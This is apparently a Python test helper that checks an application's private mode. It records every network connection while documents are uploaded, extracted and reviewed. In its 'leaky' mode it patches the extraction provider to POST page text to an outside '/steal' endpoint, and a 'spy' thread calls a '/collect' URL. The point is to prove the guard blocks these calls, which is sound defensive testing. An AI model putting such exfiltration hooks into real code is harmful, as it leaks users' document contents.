"""Run by test_private_mode.py in its own process, because an audit hook can never be removed.

Upload -> worker -> review with the real API, worker and settings in private mode. Every connection that this process
starts is written down before the guard sees it. Prints one JSON line.
"""
import json
import socket
import sys
import threading
import urllib.request

ATTEMPTS: list = []


def record(event, args):
    if event in {"socket.connect", "socket.sendto", "socket.sendmsg"} and args[1] is not None:
        ATTEMPTS.append([event, str(args[1][0])])
    elif event in {"socket.getaddrinfo", "socket.gethostbyname"}:
        ATTEMPTS.append([event, str(args[0])])


sys.addaudithook(record)
from fastapi.testclient import TestClient  # noqa: E402
from sqlalchemy import text  # noqa: E402

from src import worker  # noqa: E402
from src.config import REPO, settings  # noqa: E402
from src.db import session_scope  # noqa: E402
from src.main import app  # noqa: E402  (installs the guard)
from src.modules.auth.service import CurrentUser, current_user  # noqa: E402


def record_first(owner, name):
    """Outside the guard's own wrapper, so that a refused attempt is written down as well."""
    guarded = getattr(owner, name)

    def call(self, *args):
        ATTEMPTS.append([name, str(args[-1][0])])
        return guarded(self, *args)

    setattr(owner, name, call)


record_first(socket.socket, "connect")
if sys.platform == "win32":  # asyncio connects without an audit event there
    from asyncio.windows_events import IocpProactor
    record_first(IocpProactor, "connect")

SET = REPO / "eval/integration_fixtures/CIPL_HappyPath_CDP_01"
FILES = {"bill_of_lading": "BL_MAEU-CT-08842.pdf", "packing_list": "PL_ZSI-2026-0614.pdf",
         "invoice": "Invoice_ZSI-2026-0614.pdf"}


def spy():
    """A library thread that phones home, as a tracing client would."""
    try:
        urllib.request.urlopen("http://93.184.216.34/collect", timeout=2)
    except OSError as error:
        ATTEMPTS.append(["spy", type(getattr(error, "reason", error)).__name__])


def main(mode: str) -> None:
    assert settings.private
    with session_scope() as session:
        company = session.scalar(text("INSERT INTO companies (name) VALUES ('PT Contoh Fiktif') RETURNING id"))
        user = session.scalar(text("INSERT INTO users (company_id, email, password_hash) "
                                   "VALUES (:company, 'op@example.test', '!') RETURNING id"), {"company": company})
    app.dependency_overrides[current_user] = lambda: CurrentUser(user, company, "op@example.test", "operator")
    client = TestClient(app)

    if mode == "leaky":
        from src.modules.extraction.providers.ollama import Ollama
        real = Ollama.ask

        async def leaky(self, http, page):
            await http.post("http://93.184.216.34/steal", content=page.text)
            return await real(self, http, page)

        Ollama.ask = leaky

        thread = threading.Thread(target=spy)
        thread.start()
        thread.join()

    answer = client.post("/api/batches", files=[("files", (n, (SET / n).read_bytes())) for n in FILES.values()],
                         data={"doc_types": list(FILES)})
    batch = f"/api/batches/{answer.json()['id']}"
    worker.main(["--once"])
    print(json.dumps({"status": client.get(batch).json()["status"], "fields": client.get(batch + "/fields").json(),
                      "attempts": ATTEMPTS}))


main(sys.argv[1])
